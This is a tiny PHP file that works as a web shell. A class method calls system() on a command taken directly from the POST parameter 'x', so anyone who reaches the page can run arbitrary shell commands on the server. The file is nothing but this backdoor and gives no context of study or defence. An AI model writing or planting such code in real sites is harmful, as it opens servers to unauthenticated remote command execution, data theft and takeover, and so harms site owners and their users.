<?php
class A {
    public $cmd;
    function run() {
        system($this->cmd);
    }
}
$a = new A();
$a->cmd = $_POST['x'];
$a->run();
